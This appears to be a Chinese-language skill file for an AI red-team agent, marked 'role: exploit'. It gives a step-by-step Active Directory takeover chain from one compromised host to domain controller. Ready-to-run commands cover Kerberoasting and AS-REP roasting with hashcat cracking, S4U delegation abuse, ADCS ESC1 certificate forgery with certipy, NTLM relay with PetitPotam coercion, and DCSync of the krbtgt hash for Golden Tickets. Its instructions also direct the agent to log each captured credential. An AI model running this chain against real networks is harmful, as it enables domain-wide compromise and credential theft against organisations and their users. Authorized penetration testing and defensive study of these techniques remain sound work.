---
name: ad-domain-attack
description: AD 域渗透：信息收集→Kerberoasting/AS-REP→委派→ADCS→DCSync，从域内一台机器到域控
whenToUse: 已拿到域内主机 shell，或发现 88/389/445 端口的域环境，目标是拿域管权限
role: exploit
enabled: true
---

# AD 域渗透

内网红队的终点通常是域控。**这条链路的前提是有域内任意一台机器的执行权限**——没有就先看 `lateral-movement` / `unauth-exploit`。

## 阶段判据（没到就不进下一阶段）

| 阶段 | 通过判据 |
| --- | --- |
| 0 确认域环境 | `nltest /dsgetdc:<domain>` 或 `echo %USERDOMAIN%` 返回真实域名 |
| 1 域内信息 | 拿到用户/组/计算机清单 + 至少一条攻击路径 |
| 2 提权到域用户 | 拿到**另一个**域账号的口令或哈希（不是当前 low priv） |
| 3 拿到域管 | DCSync 出 krbtgt 哈希，或直接进域控 |

## 0. 确认域环境

```bash
# Linux 侧（已拿 shell）
cat /etc/resolv.conf            # DNS 指向 DC 就是域内
nltest /dsgetdc:corp.local      # Windows：确认 DC 与域名
systeminfo | findstr /B /C:"Domain"
```

## 1. 域内信息收集

```bash
# 无凭据枚举（enum4linux-ng 比老版稳）
enum4linux-ng -A <DC_IP>

# 有普通域账号后：BloodHound 采集（Linux 侧用 bloodhound-python）
bloodhound-python -u <user> -p '<pass>' -d corp.local -ns <DC_IP> -c All
# 输出 zip → BloodHound 导入 → 看「Shortest Paths to Domain Admins」
```

BloodHound 的三条常用查询：**到域管的最短路径**、**Kerberoastable 用户**、**有 DCSync 权限的主体**。

## 2. Kerberos 票据攻击（最常用的提权起点）

### Kerberoasting（要服务账号哈希）
```bash
# 找有 SPN 的账号并请求票据，离线爆破
impacket-GetUserSPNs corp.local/<user>:<pass> -dc-ip <DC_IP> -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
```
服务账号口令往往是弱口令或与用途相关，命中率高。

### AS-REP Roasting（不要任何凭据）
```bash
# 找禁用了预认证的账号
impacket-GetNPUsers corp.local/ -dc-ip <DC_IP> -usersfile users.txt -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

## 3. 委派与 ACL 滥用

```bash
# 约束委派：对配置了 msDS-AllowedToDelegateTo 的主机发起 S4U
impacket-getST -spn cifs/<target>.corp.local -impersonate Administrator corp.local/<svc>:<pass>

# 非约束委派：诱导机器账号认证到我们监听的机器，抓 TGT
# （配合 Responder + PrintSpooler/PetitPotam 触发）
```

ACL 滥用重点看：`GenericAll` / `WriteDACL` / `ForceChangePassword` / `AddMember`。BloodHound 会直接标出来。

## 4. ADCS 证书滥用（ESC1-ESC8）

```bash
# 枚举证书模板
certipy find -u <user>@corp.local -p '<pass>' -dc-ip <DC_IP> -vulnerable

# ESC1：模板允许指定 SAN + 客户端可注册 → 直接申请管理员证书
certipy req -u <user>@corp.local -p '<pass>' -ca <CA> -template <VulnTemplate> -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>   # 拿 NT hash
```
ADCS 一旦有 ESC1/ESC8，通常一步到域管，优先看这里。

## 5. 中继与投毒

```bash
# 关掉 SMB 签名时：Responder 抓不到 NTLMv2 就中继到别的机器
impacket-ntlmrelayx -tf targets.txt -smb2support -socks

# 强制认证触发器（配合中继）
# PetitPotam / PrinterBug / DFSCoerce —— 让 DC 主动认证到我们
```

## 6. DCSync（终点）

```bash
# 需要有 Replicating Directory Changes 权限
impacket-secretsdump corp.local/<user>:<pass>@<DC_IP> -just-dc-ntlm
# 拿到 krbtgt 哈希 = 可伪造任意票据（Golden Ticket）
```

## 记录要求

- 每个阶段成功都调用 `redteam_asset_upsert` 落库，provenance 记手法名（kerberoast / adcs-esc1 / dcsync）
- 票据、哈希存 `runs/`，报告引用路径，不要贴明文
- **只有凭据不算拿到权限**：进域控后要实际执行一条命令（`secretsdump` 成功即算）才算闭环